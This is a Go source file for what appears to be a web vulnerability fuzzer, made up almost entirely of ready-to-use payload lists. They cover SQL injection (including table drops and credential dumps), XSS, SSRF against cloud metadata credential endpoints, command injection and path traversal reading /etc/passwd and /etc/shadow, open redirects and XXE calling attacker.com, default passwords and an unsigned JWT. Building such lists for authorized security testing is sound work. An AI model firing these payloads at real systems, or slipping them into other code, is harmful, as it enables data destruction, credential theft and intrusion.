package fuzzer

// SQL Injection payloads
var SQLiPayloads = []string{
	// Basic SQL injection
	"'",
	"''",
	"' OR '1'='1",
	"' OR '1'='1' --",
	"' OR '1'='1' /*",
	"' OR 1=1--",
	"' OR 1=1#",
	"admin'--",
	"admin' #",
	"admin'/*",
	
	// UNION based
	"' UNION SELECT NULL--",
	"' UNION SELECT NULL,NULL--",
	"' UNION SELECT NULL,NULL,NULL--",
	"' UNION SELECT 1,2,3--",
	"' UNION SELECT username,password FROM users--",
	
	// Time-based blind
	"' OR SLEEP(5)--",
	"'; WAITFOR DELAY '0:0:5'--",
	"' OR pg_sleep(5)--",
	"1' AND SLEEP(5)#",
	
	// Error-based
	"' AND 1=CONVERT(int,@@version)--",
	"' AND extractvalue(1,concat(0x7e,version()))--",
	
	// Stacked queries
	"'; DROP TABLE users--",
	"'; INSERT INTO users VALUES('hacker','hacked')--",
}

// XSS payloads
var XSSPayloads = []string{
	// Basic XSS
	"<script>alert(1)</script>",
	"<script>alert('XSS')</script>",
	"<ScRiPt>alert(1)</ScRiPt>",
	
	// Event handlers
	"<img src=x onerror=alert(1)>",
	"<svg onload=alert(1)>",
	"<body onload=alert(1)>",
	"<input onfocus=alert(1) autofocus>",
	"<marquee onstart=alert(1)>",
	"<video><source onerror=alert(1)>",
	
	// Encoded payloads
	"<script>alert(String.fromCharCode(88,83,83))</script>",
	"<img src=x onerror=\"&#x61;&#x6c;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;\">",
	
	// JavaScript URI
	"javascript:alert(1)",
	"javascript:alert(document.domain)",
	
	// Data URI
	"<object data=\"data:text/html,<script>alert(1)</script>\">",
	
	// Template literals
	"${alert(1)}",
	"{{constructor.constructor('alert(1)')()}}",
	
	// Polyglot
	"jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcLiCk=alert() )//",
}

// SSRF payloads
var SSRFPayloads = []string{
	// Localhost variations
	"http://localhost/",
	"http://127.0.0.1/",
	"http://127.0.0.1:80/",
	"http://127.0.0.1:443/",
	"http://127.0.0.1:22/",
	"http://127.1/",
	"http://0.0.0.0/",
	"http://0/",
	
	// Cloud metadata endpoints
	"http://169.254.169.254/",
	"http://169.254.169.254/latest/meta-data/",
	"http://169.254.169.254/latest/meta-data/iam/security-credentials/",
	"http://metadata.google.internal/",
	"http://169.254.169.254/metadata/v1/",
	
	// Internal network
	"http://192.168.0.1/",
	"http://192.168.1.1/",
	"http://10.0.0.1/",
	"http://172.16.0.1/",
	
	// DNS rebinding / bypass
	"http://localtest.me/",
	"http://127.0.0.1.nip.io/",
	"http://spoofed.burpcollaborator.net/",
	
	// File protocol
	"file:///etc/passwd",
	"file:///c:/windows/win.ini",
	
	// Gopher protocol
	"gopher://127.0.0.1:6379/_INFO",
}

// Command injection payloads
var CommandInjectionPayloads = []string{
	// Basic command injection
	"; id",
	"| id",
	"& id",
	"` id `",
	"$(id)",
	"; whoami",
	"| whoami",
	"& whoami",
	
	// Chained commands
	"; ls -la",
	"| cat /etc/passwd",
	"; cat /etc/passwd",
	"& cat /etc/passwd",
	
	// Windows commands
	"& dir",
	"| dir",
	"; dir",
	"& type C:\\Windows\\win.ini",
	
	// Encoded
	"%0aid",
	"%0a%0dls",
	
	// Blind injection
	"; sleep 5",
	"| sleep 5",
	"& sleep 5 &",
	"; ping -c 5 127.0.0.1",
	"| ping -n 5 127.0.0.1",
}

// Path traversal payloads
var PathTraversalPayloads = []string{
	// Basic traversal
	"../../../etc/passwd",
	"..\\..\\..\\windows\\win.ini",
	"....//....//....//etc/passwd",
	"..%2f..%2f..%2fetc/passwd",
	"..%252f..%252f..%252fetc/passwd",
	
	// Null byte
	"../../../etc/passwd%00",
	"../../../etc/passwd%00.jpg",
	
	// Encoded variations
	"..%c0%af..%c0%af..%c0%afetc/passwd",
	"%2e%2e/%2e%2e/%2e%2e/etc/passwd",
	
	// Absolute paths
	"/etc/passwd",
	"C:\\Windows\\win.ini",
	"/etc/shadow",
	"/etc/hosts",
	
	// Wrapper bypasses
	"....//....//....//etc/passwd",
	"..../..../..../etc/passwd",
}

// Open redirect payloads
var OpenRedirectPayloads = []string{
	// Basic redirects
	"https://evil.com",
	"//evil.com",
	"https://evil.com/path",
	
	// Protocol-relative
	"//attacker.com",
	"///attacker.com",
	"////attacker.com",
	
	// Encoded
	"https:%2f%2fevil.com",
	"//evil%2ecom",
	
	// Using @ symbol
	"https://trusted.com@evil.com",
	"//trusted.com@evil.com/",
	
	// Unicode/homograph
	"https://evіl.com",  // Using Cyrillic 'і'
	
	// JavaScript
	"javascript:alert(document.domain)",
	"data:text/html,<script>alert(1)</script>",
	
	// Common bypasses
	"/\\evil.com",
	"/evil.com",
	"https:evil.com",
}

// Broken access control payloads (IDOR)
var IDORPayloads = []string{
	"1",
	"2",
	"3",
	"0",
	"-1",
	"admin",
	"root",
	"../1",
	"1/../../2",
}

// XXE payloads
var XXEPayloads = []string{
	`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`,
	`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/">]><foo>&xxe;</foo>`,
	`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]><foo></foo>`,
}

// Authentication bypass payloads
var AuthBypassPayloads = []string{
	// Common credentials
	"admin",
	"password",
	"admin123",
	"12345",
	
	// JWT manipulation
	"eyJhbGciOiJub25lIn0.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiYWRtaW4iOnRydWV9.",
}
